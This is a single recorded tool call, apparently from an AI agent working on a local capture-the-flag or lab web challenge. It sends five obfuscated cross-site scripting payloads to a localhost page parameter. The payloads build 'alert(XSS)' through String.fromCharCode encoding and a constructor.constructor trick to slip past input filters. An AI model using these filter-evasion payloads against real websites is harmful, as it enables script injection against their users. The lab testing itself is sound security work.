# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":5,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["constructor.constructor(String.fromCharCode(97,108,101,114,116,40,88,83,83,41))()","alert(String.fromCharCode(88,83,83),String.fromCharCode(88,83,83))","alert(String.fromCharCode(88,83,83,0))","window[String.fromCharCode(97,108,101,114,116)](String.fromCharCode(88,83,83))","alert(parseInt(String.fromCharCode(88,83,83)))"]}},"identifier":"xss_string_build_variants"}
```

